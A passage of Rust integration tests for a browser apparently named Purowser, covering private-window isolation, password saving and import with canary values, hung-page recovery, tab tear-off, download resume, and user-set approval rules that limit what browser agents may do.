    let normal_cookies = app.call(Command::Eval {
        tab: None,
        js: "document.cookie".into(),
    });
    assert!(
        !normal_cookies.to_string().contains(&secret),
        "{normal_cookies}"
    );

    // Agents: no private tab listed, their pages go to the normal window.
    let listed = a.ok("page.list", json!({}));
    assert!(!listed.to_string().contains(&secret), "{listed}");
    a.ok("page.open", json!({"url": fx.url("/page?title=Agent")}));
    app.until("the agent's page in the normal window", |s| {
        s["windows"][0]["tabs"]
            .as_array()
            .is_some_and(|t| t.iter().any(|t| t["owner"] == "agent:spy"))
    });
    let st = app.state();
    assert!(
        !st["windows"][1]["tabs"]
            .as_array()
            .unwrap()
            .iter()
            .any(|t| t["owner"] != "human"),
        "{st}"
    );
    // The assistant doesn't open in it.
    pw(&mut app, "assistant".into());
    std::thread::sleep(Duration::from_millis(300));
    assert!(app.state()["windows"][1]["assistant"].is_null());

    // The last private window closed: a new one starts empty.
    pw(&mut app, "close".into());
    app.until("the private window closed", |s| {
        s["windows"].as_array().is_some_and(|w| w.len() == 1)
    });
    std::thread::sleep(Duration::from_millis(300));
    // With the setting on, saved passwords fill in the next private window's pages.
    for action in ["open", "pick:private_passwords:on", "close"] {
        app.call(Command::SettingsWindow {
            action: action.into(),
        });
    }
    app.call(Command::MenuAction {
        selector: "newPrivateWindow:".into(),
    });
    app.until("a new private window", |s| {
        s["windows"][1]["private"] == true
    });
    if let Some(dir) = std::env::var_os("PW_SHOTS") {
        std::thread::sleep(Duration::from_millis(500));
        let dir = std::path::PathBuf::from(dir);
        pw(
            &mut app,
            format!("screenshot:{}", dir.join("private-new-tab.png").display()),
        );
    }

    pw(
        &mut app,
        format!("navigate:{}", fx.url("/page?title=Again")),
    );
    app.until("its page", |s| {
        s["windows"][1]["tabs"][0]["title"] == "Again"
    });
    assert_eq!(pw(&mut app, "passwords".into()), json!(true));
    let again = pw(
        &mut app,
        "eval:document.cookie + '|' + (localStorage.getItem('s') || '')".into(),
    );
    assert_eq!(again, json!("|"), "a new private window starts empty");
    pw(&mut app, "close".into());
    let kept = app.quit_keep_profile();
    assert_eq!(kept.path(), profile.as_path());

    // The sweep: the whole profile, and in Purowser's folders WebKit and the URL system keep (shared with other
    // profiles, so large) every file written during the test.
    let home = std::path::PathBuf::from(std::env::var("HOME").unwrap());
    let mut roots = vec![profile.clone()];
    for sub in [
        "Library/WebKit",
        "Library/Caches",
        "Library/HTTPStorages",
        "Library/Saved Application State",
    ] {
        let dir = home.join(sub);
        if let Ok(entries) = std::fs::read_dir(&dir) {
            for e in entries.flatten() {
                if e.file_name()
                    .to_string_lossy()
                    .starts_with("dev.purowser.Purowser")
                {
                    roots.push(e.path());
                }
            }
        }
    }
    let holds = |word: &str| -> Vec<String> {
        let mut found = vec![];
        for root in &roots {
            for path in walk_files(root) {
                let fresh = root == &profile
                    || std::fs::metadata(&path)
                        .and_then(|m| m.modified())
                        .is_ok_and(|t| t >= started);
                if !fresh {
                    continue;
                }
                if let Ok(bytes) = std::fs::read(&path)
                    && bytes.windows(word.len()).any(|w| w == word.as_bytes())
                {
                    found.push(path.display().to_string());
                }
            }
        }
        found
    };
    let normal_found = holds(&normal);
    assert!(
        normal_found.iter().any(|p| p.ends_with("history.json")),
        "the normal window's visit is found (the sweep works): {normal_found:?}"
    );
    let leaked = holds(&secret);
    assert!(
        leaked.is_empty(),
        "the private window left its word in {leaked:?}"
    );
}

/// IT-380: a right click on the page itself (no link, image or selection) offers the page's commands: Save Page As…,
/// Print…, View Page Source, and the Web Inspector's Inspect Element (developer extras are on in every build).
/// View Page Source opens the source next to the page.
#[test]
#[ignore]
fn it380_page_context_menu() {
    let fx = Fixtures::start();
    let mut app = launch_with_page(&fx, "Start");
    let tabs = |app: &mut App| app.state()["windows"][0]["tabs"].as_array().unwrap().len();
    let before = tabs(&mut app);
    app.call(Command::PageMenu {
        x: 400.0,
        y: 400.0,
        title: "View Page Source".into(),
    });
    let start = Instant::now();
    let seen = loop {
        let seen = app.call(Command::PageMenuTitles);
        if !seen.is_null() {
            break seen;
        }
        assert!(
            start.elapsed() < Duration::from_secs(5),
            "no context menu opened"
        );
        std::thread::sleep(Duration::from_millis(50));
    };
    let titles: Vec<String> = serde_json::from_value(seen.clone()).unwrap();
    for wanted in [
        "Reload",
        "Save Page As…",
        "Print…",
        "View Page Source",
        "Inspect Element",
    ] {
        assert!(
            titles.iter().any(|t| t == wanted),
            "{wanted} missing from {titles:?}"
        );
    }
    app.until("the source opened", |s| {
        s["windows"][0]["tabs"].as_array().unwrap().len() == before + 1
    });
    app.quit();
}

/// IT-381: passwords beyond the save offer. A new-password field offers a strong password, which goes into it and
/// its "again" field, and is offered for saving when the form is sent. A sign-in in two steps (the email first, the
/// password on the next page) is saved under that email. Passwords exported as CSV are imported (sealed, never in
/// plain text in the profile); one already saved is kept, and rows without a web address are left out.
#[test]
#[ignore]
fn it381_password_suggest_steps_and_import() {
    use serde_json::json;
    let fx = Fixtures::start();
    let mut app = App::launch(&["--control", &fx.url("/signup")]);
    app.wait(None, "finished", 0);
    let center = |app: &mut App, id: &str| -> (f64, f64) {
        let at = app.eval(&format!(
            "(() => {{ const r = document.getElementById('{id}').getBoundingClientRect(); \
             return (r.left + r.width / 2) + ',' + (r.top + r.height / 2); }})()"
        ));
        let (x, y) = at.split_once(',').expect("a point");
        (x.parse().unwrap(), y.parse().unwrap())
    };
    let pw = |app: &mut App, action: &str| {
        app.call(Command::Passwords {
            action: action.into(),
        })
    };
    let wait_bar = |app: &mut App| -> Option<String> {
        for _ in 0..50 {
            let bar = app.call(Command::Passwords {
                action: "state".into(),
            })["bar"]
                .as_str()
                .map(str::to_string);
            if bar.is_some() {
                return bar;
            }
            std::thread::sleep(Duration::from_millis(100));
        }
        None
    };
    app.call(Command::Key {
        key: "\u{1b}".into(),
        modifiers: String::new(),
        key_code: Some(53),
    });

    // A strong password for a new-password field.
    app.eval("document.getElementById('u').value = 'ann'; 1");
    let (x, y) = center(&mut app, "pw");
    app.call(Command::AppClick { x, y });
    let mut offered = false;
    for _ in 0..30 {
        if pw(&mut app, "state")["suggest"] == true {
            offered = true;
            break;
        }
        std::thread::sleep(Duration::from_millis(100));
    }
    assert!(offered, "{}", pw(&mut app, "state"));
    assert_eq!(pw(&mut app, "suggest"), json!(true));
    let mut both = String::new();
    for _ in 0..30 {
        both = app.eval(
            "document.getElementById('pw').value + ' ' + document.getElementById('pw2').value",
        );
        if both.len() > 2 {
            break;
        }
        std::thread::sleep(Duration::from_millis(100));
    }
    let (a, b) = both.split_once(' ').unwrap();
    assert_eq!(a, b, "the password and its again field match");
    assert_eq!(a.len(), 23, "four groups of five: {a}");
    assert!(a.chars().filter(|c| *c == '-').count() == 3, "{a}");
    let (gx, gy) = center(&mut app, "go");
    app.call(Command::AppClick { x: gx, y: gy });
    assert_eq!(
        wait_bar(&mut app).as_deref(),
        Some("Save the password for ann on 127.0.0.1?")
    );
    pw(&mut app, "later");

    // A sign-in in two steps: saved under the email the first step sent.
    app.call(Command::Navigate {
        text: fx.url("/step1"),
    });
    app.until("step 1", |s| {
        s["windows"][0]["tabs"][0]["title"] == "Sign in"
    });
    app.eval("document.getElementById('e').value = 'bo@example.com'; 1");
    let (nx, ny) = center(&mut app, "next");
    app.call(Command::AppClick { x: nx, y: ny });
    app.until("step 2", |s| {
        s["windows"][0]["tabs"][0]["url"]
            .as_str()
            .is_some_and(|u| u.contains("/step2"))
    });
    std::thread::sleep(Duration::from_millis(300));
    app.eval("document.getElementById('pw').value = 'two-step-pw'; 1");
    let (sx, sy) = center(&mut app, "go");
    app.call(Command::AppClick { x: sx, y: sy });
    assert_eq!(
        wait_bar(&mut app).as_deref(),
        Some("Save the password for bo@example.com on 127.0.0.1?")
    );
    pw(&mut app, "save");
    let mut list = Value::Null;
    for _ in 0..50 {
        list = pw(&mut app, "list");
        if list.as_array().is_some_and(|l| !l.is_empty()) {
            break;
        }
        std::thread::sleep(Duration::from_millis(100));
    }
    assert_eq!(
        list,
        json!([{"site": "127.0.0.1", "username": "bo@example.com"}])
    );

    // Import: a CSV export with a header, quoting, an app's row and a row already saved.
    let dir = tempfile::tempdir().unwrap();
    let csv = dir.path().join("export.csv");
    std::fs::write(
        &csv,
        "name,url,username,password\r\n\
         Mail,https://mail.example.com/login,cy,IMPORT_CANARY_1\r\n\
         Bank,https://www.bank.example/,\"d,e\",\"IMPORT_CANARY_\"\"2\"\r\n\
         App,android://com.example.app,eve,x\r\n\
         Here,http://127.0.0.1/,bo@example.com,other\r\n",
    )
    .unwrap();
    pw(&mut app, "window:open");
    pw(&mut app, &format!("window:import:{}", csv.display()));
    let mut done = Value::Null;
    for _ in 0..50 {
        done = pw(&mut app, "window:state")["import"].clone();
        if !done.is_null() {
            break;
        }
        std::thread::sleep(Duration::from_millis(100));
    }
    assert_eq!(done, json!({"added": 2, "kept": 1, "skipped": 1}));
    let list = pw(&mut app, "list");
    for (site, user) in [
        ("mail.example.com", "cy"),
        ("bank.example", "d,e"),
        ("127.0.0.1", "bo@example.com"),
    ] {
        assert!(
            list.as_array()
                .unwrap()
                .contains(&json!({"site": site, "username": user})),
            "{site} {user} in {list}"
        );
    }
    let index = std::fs::read_to_string(app.profile().join("passwords.json")).unwrap();
    assert!(
        !index.contains("IMPORT_CANARY"),
        "imported passwords are sealed"
    );
    // The same file again: nothing new.
    pw(&mut app, &format!("window:import:{}", csv.display()));
    let mut again = Value::Null;
    for _ in 0..50 {
        again = pw(&mut app, "window:state")["import"].clone();
        if !again.is_null() {
            break;
        }
        std::thread::sleep(Duration::from_millis(100));
    }
    assert_eq!(again, json!({"added": 0, "kept": 3, "skipped": 1}));
    app.quit();
}

/// IT-335: a page that stops answering (its process paused, as macOS does to a suspended app) is noticed when the
/// user acts on it: the bar says it isn't responding, and goes by itself when the page answers again. Restart
/// Page ends its process and loads it again. Nothing pings while all is well.
#[test]
#[ignore]
fn it335_page_not_responding() {
    let fx = Fixtures::start();
    let mut app = App::launch(&[&fx.url("/page?title=Stuck")]);
    app.wait(None, "finished", 0);
    let tab = tab_id(&app.active_tab());
    // The window turns key first (an inactive window's first click only activates it).
    app.call(Command::Key {
        key: "\u{1b}".into(),
        modifiers: String::new(),
        key_code: Some(53),
    });
    let hang = |s: &Value| s["windows"][0]["hang_bar"].clone();
    assert!(hang(&app.state()).is_null());

    // Paused, then a click: the bar. (Pings go at most once a second: the key's just went.)
    assert_eq!(
        app.call(Command::SignalPage { tab, stop: true }),
        serde_json::json!(true)
    );
    std::thread::sleep(Duration::from_millis(1100));
    app.call(Command::AppClick { x: 100.0, y: 100.0 });
    let s = app.until("the bar", |s| !hang(s).is_null());
    assert_eq!(hang(&s), "“Stuck” isn't responding.");
    // Resumed: the bar goes by itself.
    app.call(Command::SignalPage { tab, stop: false });
    app.until("answered again", |s| hang(s).is_null());

    // A page waiting in its own prompt can't answer: that isn't a hang.
    app.eval("setTimeout(() => prompt('Name?'), 0); 1");
    app.until("the prompt", |s| s["windows"][0]["tabs"][0]["pending"] == 1);
    std::thread::sleep(Duration::from_millis(1100));
    app.call(Command::AppClick { x: 100.0, y: 300.0 });
    std::thread::sleep(Duration::from_millis(6000));
    assert!(hang(&app.state()).is_null(), "a prompt isn't a hang");
    app.call(Command::Click {
        control: "dialog_cancel".into(),
    });

    // Paused again: Restart Page loads it in a new process.
    app.call(Command::SignalPage { tab, stop: true });
    std::thread::sleep(Duration::from_millis(1100));
    app.call(Command::AppClick { x: 100.0, y: 100.0 });
    app.until("the bar again", |s| !hang(s).is_null());
    let since = app.seq();
    app.call(Command::Click {
        control: "hang_restart".into(),
    });
    app.wait(Some(tab), "finished", since);
    assert!(hang(&app.state()).is_null());
    assert_eq!(app.eval("document.title"), "Stuck", "it answers again");

    // Paused again, then reloaded (the toolbar's button, as ⌘R) while the bar shows: a stuck process can't take a reload, so it is restarted.
    // (A reload left it stuck: only a new tab brought the site back.)
    let tab = tab_id(&app.active_tab());
    app.call(Command::SignalPage { tab, stop: true });
    std::thread::sleep(Duration::from_millis(1100));
    app.call(Command::AppClick { x: 100.0, y: 100.0 });
    app.until("the bar once more", |s| !hang(s).is_null());
    let since = app.seq();
    app.call(Command::Click {
        control: "reload".into(),
    });
    app.wait(Some(tab), "finished", since);
    assert!(hang(&app.state()).is_null());
    assert_eq!(
        app.eval("document.title"),
        "Stuck",
        "it answers after the reload"
    );
    app.quit();
}

/// IT-336: a tab dragged out of the strip. Dropped away from any strip it goes into a new window with its page;
/// dropped on another window's strip it joins that window, and a window left without tabs closes. A window's only
/// tab dropped nowhere stays (it would be the window itself), and an agent's tab never leaves.
#[test]
#[ignore]
fn it336_tear_off_a_tab() {
    use serde_json::json;
    let fx = Fixtures::start();
    let mut app = App::launch(&["--control", &fx.url("/page?title=One")]);
    app.wait(None, "finished", 0);
    for title in ["Two", "Three"] {
        let since = app.seq();
        app.call(Command::OpenTab {
            url: Some(fx.url(&format!("/page?title={title}"))),
            owner: None,
            background: None,
        });
        app.wait(None, "finished", since);
    }
    let windows = |s: &Value| s["windows"].as_array().map(Vec::len).unwrap_or(0);
    let titles = |s: &Value, w: usize| -> Vec<String> {
        s["windows"][w]["tabs"]
            .as_array()
            .map(|t| {
                t.iter()
                    .map(|t| t["title"].as_str().unwrap_or_default().to_string())
                    .collect()
            })
            .unwrap_or_default()
    };
    let s = app.state();
    let two = s["windows"][0]["tabs"][1]["id"].as_u64().unwrap();

    // Away from any strip: a window of its own, with its page.
    app.call(Command::TabTearOff {
        window: 0,
        tab: two,
        onto: None,
    });
    let s = app.until("a second window with the tab", |s| {
        windows(s) == 2 && titles(s, 1) == ["Two"]
    });
    assert_eq!(titles(&s, 0), ["One", "Three"]);

    // Its only tab, dropped nowhere: stays.
    let moved = s["windows"][1]["tabs"][0]["id"].as_u64().unwrap();
    app.call(Command::TabTearOff {
        window: 1,
        tab: moved,
        onto: None,
    });
    std::thread::sleep(Duration::from_millis(400));
    assert_eq!(windows(&app.state()), 2);

    // Onto the first window's strip: it joins it, and the empty window closes.
    app.call(Command::TabTearOff {
        window: 1,
        tab: moved,
        onto: Some(0),
    });
    app.until("back in the first window, loaded", |s| {
        windows(s) == 1 && titles(s, 0) == ["One", "Three", "Two"]
    });

    // An agent's tab never leaves.
    let mut a = Agent::connect(app.profile());
    a.ok("hello", json!({"protocol": "0.1", "token": "stayer"}));
    a.ok("page.open", json!({"url": fx.url("/page?title=Agent")}));
    let s = app.state();
    let agent_tab = s["windows"][0]["tabs"]
        .as_array()
        .unwrap()
        .iter()
        .find(|t| t["owner"] == "agent:stayer")
        .expect("the agent's tab")["id"]
        .as_u64()
        .unwrap();
    app.call(Command::TabTearOff {
        window: 0,
        tab: agent_tab,
        onto: None,
    });
    std::thread::sleep(Duration::from_millis(400));
    assert_eq!(windows(&app.state()), 1);
    app.quit();
}

/// IT-337: an agent's page that stops answering (its process paused) gives `unresponsive`, not a timeout, and
/// `page.reload` restarts it instead of hanging.
#[test]
#[ignore]
fn it337_agent_page_unresponsive() {
    use serde_json::json;
    let fx = Fixtures::start();
    let mut app = App::launch(&["--control", &fx.url("/page?title=Human")]);
    app.wait(None, "finished", 0);
    let mut a = Agent::connect(app.profile());
    a.ok("hello", json!({"protocol": "0.1", "token": "stuck"}));
    let p = a.ok("page.open", json!({"url": fx.url("/page?title=Stuck")}))["page"].clone();
    let tab: u64 = p
        .as_str()
        .and_then(|p| p.rsplit('.').next())
        .and_then(|t| t.parse().ok())
        .expect("a page id");
    assert_eq!(
        app.call(Command::SignalPage { tab, stop: true }),
        json!(true)
    );
    // Shown in the window: a restart must not load it twice (the window's crash reload and the agent's own).
    app.call(Command::SelectTab { tab });
    let started = Instant::now();
    assert_eq!(
        a.call("tree.read", json!({"page": p})),
        Err("unresponsive".into())
    );
    // A read waits for the page to settle, then reads: each gives the page its own time.
    assert!(
        started.elapsed() < Duration::from_secs(40),
        "{:?}",
        started.elapsed()
    );
    // Reload restarts it (a paused process never reloads).
    let started = Instant::now();
    let since = app.seq();
    let r = a.ok("page.reload", json!({"page": p}));
    assert!(started.elapsed() < Duration::from_secs(15), "{r}");
    std::thread::sleep(Duration::from_millis(800));
    let s = app.state();
    let t = s["windows"][0]["tabs"]
        .as_array()
        .unwrap()
        .iter()
        .find(|t| t["id"] == json!(tab))
        .expect("the tab")
        .clone();
    assert_eq!(t["overlay"], "none", "no crash overlay: {t}");
    let commits = t["events"]
        .as_array()
        .unwrap()
        .iter()
        .filter(|e| e[0].as_u64().is_some_and(|n| n > since) && e[1] == "committed")
        .count();
    assert_eq!(commits, 1, "loaded once: {t}");
    let text = a.ok("tree.read", json!({"page": p}))["text"].clone();
    assert!(
        text.as_str().unwrap_or_default().contains("Stuck"),
        "{text}"
    );
    app.quit();
}

/// IT-338: downloads. One is written as `<name>.download` until it finishes, then gets its name. One that
/// breaks halfway keeps its partial file and WebKit's resume data: Resume asks the server for the rest (a range) and
/// finishes it byte for byte, even after the tab that started it is gone. Cancel removes the partial file.
#[test]
#[ignore]
fn it338_download_temporary_name_and_resume() {
    let fx = Fixtures::start();
    let downloads = tempfile::tempdir().unwrap();
    let mut app = App::launch(&[&fx.url("/page?title=Start")]);
    app.wait(None, "finished", 0);
    app.call(policy(
        false,
        None,
        vec![],
        Some(downloads.path().to_string_lossy().into_owned()),
    ));
    let panel = |app: &mut App| {
        app.call(Command::DownloadsPanel {
            action: "state".into(),
        })["rows"][0]
            .clone()
    };
    // A download that breaks halfway: failed, resumable, its partial file kept under the temporary name.
    app.call(Command::Navigate {
        text: fx.url("/dl/cut?n=1"),
    });
    let start = Instant::now();
    let row = loop {
        let row = panel(&mut app);
        if row["state"] == "failed" {
            break row;
        }
        assert!(
            start.elapsed() < Duration::from_secs(10),
            "no failure: {row}"
        );
        std::thread::sleep(Duration::from_millis(50));
    };
    assert_eq!(row["resumable"], true, "{row}");
    let final_path = downloads.path().join("cut-1.bin");
    let partial = downloads.path().join("cut-1.bin.download");
    assert!(partial.exists() && !final_path.exists(), "{row}");
    let half = std::fs::metadata(&partial).unwrap().len();
    assert!(half > 0 && half < 2 * 1024 * 1024, "{half}");

    // The tab that started it goes; Resume finishes it, byte for byte, under its own name.
    app.call(Command::Navigate {
        text: fx.url("/page?title=Elsewhere"),
    });
    assert_eq!(
        app.call(Command::DownloadsPanel {
            action: "resume:0".into()
        }),
        serde_json::Value::Null
    );
    let start = Instant::now();
    loop {
        let row = panel(&mut app);
        if row["state"] == "done" {
            break;
        }
        assert!(
            start.elapsed() < Duration::from_secs(10),
            "not resumed: {row}"
        );
        std::thread::sleep(Duration::from_millis(50));
    }
    assert!(!partial.exists(), "the temporary name is gone");
    assert_eq!(
        std::fs::read(&final_path).unwrap(),
        pw_stress::fixtures::cut_body()
    );
    app.quit();
}

/// IT-339: a locked password store tells the user. With the key denied (as after pressing Deny on macOS's
/// question), filling a saved password says why in the tab's password bar; an update that can't be saved comes back
/// saying why, and Try Again saves it once the key is given; Show in the passwords window says why too.
#[test]
#[ignore]
fn it339_a_locked_password_store_says_why() {
    use serde_json::json;
    let fx = Fixtures::start();
    let login = fx.url("/login");
    let mut app = App::launch(&["--control", &login]);
    app.wait(None, "finished", 0);
    let secret = "PW_CANARY_signin_31";
    let center = |app: &mut App, id: &str| -> (f64, f64) {
        let at = app.eval(&format!(
            "(() => {{ const r = document.getElementById('{id}').getBoundingClientRect(); \
             return (r.left + r.width / 2) + ',' + (r.top + r.height / 2); }})()"
        ));
        let (x, y) = at.split_once(',').expect("a point");
        (x.parse().unwrap(), y.parse().unwrap())
    };
    let fill_in = |app: &mut App, user: &str, pass: &str| {
        app.eval(&format!(
            "document.getElementById('u').value = '{user}'; document.getElementById('pw').value = '{pass}'; 1"
        ));
    };
    let pw = |app: &mut App, action: &str| {
        app.call(Command::Passwords {
            action: action.into(),
        })
    };
    let bar = |app: &mut App| pw(app, "state")["bar"].as_str().map(str::to_string);
    let wait_bar = |app: &mut App, part: &str| {
        let mut last = None;
        for _ in 0..50 {
            last = bar(app);
            if last.as_deref().is_some_and(|b| b.contains(part)) {
                return;
            }
            std::thread::sleep(Duration::from_millis(100));
        }
        panic!("the bar never said {part:?}: {last:?}");
    };
    // The window turns key first (an inactive window's first click only activates it).
    app.call(Command::Key {
        key: "\u{1b}".into(),
        modifiers: String::new(),
        key_code: Some(53),
    });
    fill_in(&mut app, "ann", secret);
    let (gx, gy) = center(&mut app, "go");
    app.call(Command::AppClick { x: gx, y: gy });
    wait_bar(&mut app, "Save the password for ann on 127.0.0.1?");
    pw(&mut app, "save");
    let profile = app.profile().to_path_buf();
    for _ in 0..50 {
        if std::fs::read_to_string(profile.join("passwords.json"))
            .unwrap_or_default()
            .contains("sealed")
        {
            break;
        }
        std::thread::sleep(Duration::from_millis(100));
    }

    // The key denied: filling says why.
    pw(&mut app, "keys:deny");
    let since = app.seq();
    app.call(Command::Click {
        control: "reload".into(),
    });
    app.wait(None, "finished", since);
    let (ux, uy) = center(&mut app, "u");
    app.call(Command::AppClick { x: ux, y: uy });
    for _ in 0..40 {
        if !pw(&mut app, "state")["fill"].is_null() {
            break;
        }
        std::thread::sleep(Duration::from_millis(100));
    }
    assert_eq!(pw(&mut app, "fill:ann"), json!(true));
    wait_bar(
        &mut app,
        "The saved password for 127.0.0.1 wasn't filled. macOS didn't give Purowser the key",
    );
    assert_eq!(
        app.eval("document.getElementById('pw').value"),
        "",
        "nothing filled"
    );
    pw(&mut app, "later");
    assert_eq!(bar(&mut app), None, "OK closes the notice");

    // Refused once, the key isn't asked for again by itself: a sign-in sent on a page needs it, to see whether
    // the password changed, and each such need put macOS's question up again.
    let asked = |app: &mut App| pw(app, "keys:asked").as_u64().unwrap();
    let after_refusal = asked(&mut app);
    for other in ["PW_other_0", "PW_other_1"] {
        fill_in(&mut app, "ann", other);
        app.call(Command::AppClick { x: gx, y: gy });
        wait_bar(&mut app, "Update the saved password for ann on 127.0.0.1?");
        assert_eq!(
            asked(&mut app),
            after_refusal,
            "not asked again for {other}"
        );
        if other == "PW_other_0" {
            pw(&mut app, "later");
        }
    }
    // An update that can't be saved comes back, saying why; Try Again saves it once the key is given. Save is the
    // user's own request: it asks again.
    pw(&mut app, "save");
    assert!(
        asked(&mut app) > after_refusal,
        "the user's Save asks again"
    );
    wait_bar(
        &mut app,
        "The password for 127.0.0.1 wasn't saved. macOS didn't give Purowser the key",
    );
    pw(&mut app, "keys:allow");
    pw(&mut app, "save");
    for _ in 0..50 {
        if bar(&mut app).is_none() {
            break;
        }
        std::thread::sleep(Duration::from_millis(100));
    }
    assert_eq!(bar(&mut app), None, "saved on the second try");
    let since = app.seq();
    app.call(Command::Click {
        control: "reload".into(),
    });
    app.wait(None, "finished", since);
    let (ux, uy) = center(&mut app, "u");
    app.call(Command::AppClick { x: ux, y: uy });
    for _ in 0..40 {
        if !pw(&mut app, "state")["fill"].is_null() {
            break;
        }
        std::thread::sleep(Duration::from_millis(100));
    }
    assert_eq!(pw(&mut app, "fill:ann"), json!(true));
    app.until_eval(
        None,
        "document.getElementById('pw').value === 'PW_other_1'",
        "the updated password filled",
    );

    // Show in the passwords window says why too.
    pw(&mut app, "keys:deny");
    pw(&mut app, "window:open");
    pw(&mut app, "window:auth:yes");
    pw(&mut app, "window:show:0");
    let mut unread = Value::Null;
    for _ in 0..50 {
        unread = pw(&mut app, "window:state")["unread"].clone();
        if !unread.is_null() {
            break;
        }
        std::thread::sleep(Duration::from_millis(100));
    }
    assert!(
        unread
            .as_str()
            .is_some_and(|u| u.contains("The saved password for 127.0.0.1 couldn't be opened.")),
        "{unread}"
    );
    assert!(pw(&mut app, "window:state")["rows"][0]["shown_chars"].is_null());
    pw(&mut app, "window:close");
    app.quit();
}

/// IT-340: agent approvals are the user's settings (D-42): ask, allow or refuse, from the browser's Agent Approvals
/// window, `pw approval`, or a host's `--approval` flag (a daemon's sessions). Agents never change them.
/// - By default an agent saves into its own vault without a question; made `ask`, it is asked.
/// - `refuse` is `forbidden` at once, naming the setting; `allow` goes ahead without a question.
/// - `sign-in`: `refuse` overrides grants; `allow` needs none.
/// - A flag fixes a setting: the window shows it and can't change it. Headless, a flag still refuses.
#[test]
#[ignore]
fn it340_agent_approvals_are_the_users_settings() {
    use serde_json::json;
    let fx = Fixtures::start();
    let login = fx.url("/login");
    let mut app = App::launch(&[
        "--control",
        "--approval",
        "tab-copy=refuse",
        &fx.url("/page?title=Human"),
    ]);
    app.wait(None, "finished", 0);
    let profile = app.profile().to_path_buf();
    let mut a = Agent::connect(&profile);
    a.ok("hello", json!({"protocol": "0.1", "token": "worker"}));
    let ap = |app: &mut App, action: &str| {
        app.call(Command::Approvals {
            action: action.into(),
        })
    };
    let pw_cli = |args: &[&str]| -> String {
        let bundle = pw_stress::app::bundle_path().expect("PUROWSER_APP");
        let out = std::process::Command::new(bundle.join("Contents/MacOS/pw"))
            .arg("--profile")
            .arg(&profile)
            .args(args)
            .output()
            .expect("pw runs");
        assert!(
            out.status.success(),
            "pw {args:?}: {}",
            String::from_utf8_lossy(&out.stderr)
        );
        String::from_utf8_lossy(&out.stdout).to_string()
    };
    let bar = |app: &mut App| {
        app.state()["windows"][0]["agent_bar"]
            .as_str()
            .map(str::to_string)
    };

    // The defaults, as the window shows them; the flag's setting is fixed.
    ap(&mut app, "open");
    let state = ap(&mut app, "state");
    assert_eq!(
        state["approvals"]["own-sign-ins"],
        json!({"answer": "allow", "enabled": true})
    );
    assert_eq!(
        state["approvals"]["export-data"],
        json!({"answer": "ask", "enabled": true})
    );
    assert_eq!(
        state["approvals"]["tab-copy"],
        json!({"answer": "refuse", "enabled": false})
    );
    assert_eq!(
        ap(&mut app, "state")["approvals"]["tab-copy"]["enabled"],
        false,
        "the window can't change what the flag fixed"
    );
    assert_eq!(
        a.call("page.fork_request", json!({"timeout_ms": 30_000})),
        Err("forbidden".into())
    );
    assert!(
        a.last_error["message"]
            .as_str()
            .is_some_and(|m| m.contains("tab-copy")),
        "{}",
        a.last_error
    );

    // Its own vault: no question by default.
    a.ok(
        "credential.add",
        json!({"site": "127.0.0.1", "username": "w1", "password": "PW_CANARY_signin_31"}),
    );
    assert_eq!(bar(&mut app), None, "nobody was asked");
    // Made `ask` in the window: asked, and declined.
    ap(&mut app, "pick:own-sign-ins=ask");
    assert!(
        std::fs::read_to_string(profile.join("agent-approvals.json"))
            .unwrap()
            .contains("\"own-sign-ins\": \"ask\"")
    );
    let path = profile.clone();
    let call = std::thread::spawn(move || {
        let mut c = Agent::connect(&path);
        c.ok("hello", json!({"protocol": "0.1", "token": "worker"}));
        c.call(
            "credential.add",
            json!({"site": "127.0.0.1", "username": "w2", "password": "PW_x_12345"}),
        )
    });
    app.until("the user is asked", |s| {
        s["windows"][0]["agent_bar"]
            .as_str()
            .is_some_and(|t| t.contains("asks to save a sign-in for 127.0.0.1 in its own vault"))
    });
    app.call(Command::Click {
        control: "agent_bar_secondary".into(),
    });
    assert_eq!(call.join().unwrap(), Err("forbidden".into()));

    // `refuse` from the shell: at once, naming the setting.
    let out = pw_cli(&["approval", "export-data", "refuse"]);
    assert!(out.contains("refuse"), "{out}");
    assert_eq!(a.call("session.export", json!({})), Err("forbidden".into()));
    assert!(
        a.last_error["message"]
            .as_str()
            .is_some_and(|m| m.contains("export-data")),
        "{}",
        a.last_error
    );
    let all: Value = serde_json::from_str(&pw_cli(&["--json", "approvals"])).expect("json");
    assert_eq!(all["export-data"], json!({"answer": "refuse", "set": true}));
    assert_eq!(all["decrypt"], json!({"answer": "ask", "set": false}));
    // The window follows the file.
    ap(&mut app, "open");
    assert_eq!(
        ap(&mut app, "state")["approvals"]["export-data"]["answer"],
        "refuse"
    );

    // `allow`: no question. Network contents of its own tabs go on at once.
    pw_cli(&["approval", "network-contents", "allow"]);
    let r = a.ok("net.config", json!({"contents": true}));
    assert_eq!(r["contents"], true);
    assert_eq!(bar(&mut app), None);
    a.ok("net.config", json!({"contents": false}));

    // `sign-in`: shared sign-ins (saved without a question when `shared-sign-ins` allows it).
    pw_cli(&["approval", "shared-sign-ins", "allow"]);
    a.ok(
        "credential.add",
        json!({"site": "127.0.0.1", "username": "team", "password": "PW_CANARY_signin_31", "shared": true}),
    );
    let mut b = Agent::connect(&profile);
    b.ok("hello", json!({"protocol": "0.1", "token": "helper"}));
    let p = b.ok("page.open", json!({"url": login}))["page"].clone();
    let tree = b.ok("tree.view", json!({"page": p}));
    let user = node(&tree, "textbox", "Username")["ref"].clone();
    // `allow`: no grant, no question.
    pw_cli(&["approval", "sign-in", "allow"]);
    assert_eq!(
        b.ok("credential.list", json!({}))["credentials"],
        json!([{"site": "127.0.0.1", "username": "team", "granted": true, "vault": "agents"}])
    );
    b.ok(
        "act.fill_credential",
        json!({"page": p, "target": {"ref": user}, "field": "username"}),
    );
    // `refuse`: even with a grant.
    std::fs::write(
        profile.join("credential-grants.json"),
        r#"{"grants": [["helper", "127.0.0.1"]]}"#,
    )
    .unwrap();
    pw_cli(&["approval", "sign-in", "refuse"]);
    assert_eq!(
        b.call(
            "act.fill_credential",
            json!({"page": p, "target": {"ref": user}, "field": "username"})
        ),
        Err("forbidden".into())
    );
    assert!(
        b.last_error["message"]
            .as_str()
            .is_some_and(|m| m.contains("sign-in")),
        "{}",
        b.last_error
    );
    // Back to the default.
    pw_cli(&["approval", "sign-in", "default"]);
    let all: Value = serde_json::from_str(&pw_cli(&["--json", "approvals"])).expect("json");
    assert_eq!(all["sign-in"], json!({"answer": "ask", "set": false}));
    drop((a, b));
    ap(&mut app, "close");
    app.quit();

    // Headless: `ask` keeps the old rule (site data needs no question); a flag refuses.
    let mut open_host = App::launch(&["--headless", &login]);
    open_host.wait(None, "finished", 0);
    let mut h = Agent::connect(open_host.profile());
